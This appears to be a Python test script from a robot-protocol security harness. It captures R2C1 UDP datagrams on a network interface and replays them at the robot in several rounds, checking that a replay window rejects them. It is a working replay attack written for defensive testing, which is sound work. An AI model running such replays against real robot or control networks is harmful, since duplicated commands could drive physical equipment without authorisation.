"""Replay captured R2C1 datagrams verbatim (same wire sequences).

Run inside the robot network namespace (on-path capture at robot ingress):
  docker run --rm --network container:rst-robot --cap-add NET_RAW \
    -v ./attacks:/attacks:ro rst-attacker python /attacks/replay.py

Expected defense: the 2048-slot replay window rejects duplicate sequences;
zero replayed commands are forwarded.
"""
from __future__ import annotations

import argparse
import json
import time

import ravenlink


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", default="eth0")
    ap.add_argument("--capture", type=int, default=200)
    ap.add_argument("--capture-timeout", type=float, default=10.0)
    ap.add_argument("--target", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=36010)
    ap.add_argument("--replay-rate", type=float, default=1000.0)
    ap.add_argument("--rounds", type=int, default=3)
    ap.add_argument("--duration", type=float, default=30.0,
                    help="runner window budget; bounds the capture phase")
    args = ap.parse_args()

    captured = ravenlink.sniff_r2c1(args.iface, args.capture,
                                  min(args.capture_timeout, args.duration / 2))
    if not captured:
        print(json.dumps({"attack": "replay", "error": "no R2C1 traffic captured"}), flush=True)
        return
    t0 = time.time()
    rounds = []
    for _ in range(args.rounds):
        rounds.append(ravenlink.udp_send(captured, (args.target, args.port), args.replay_rate))
    print(json.dumps({
        "attack": "replay",
        "captured": len(captured),
        "rounds": rounds,
        "replayed_total": len(captured) * args.rounds,
        "start_wall": t0,
    }), flush=True)


if __name__ == "__main__":
    main()
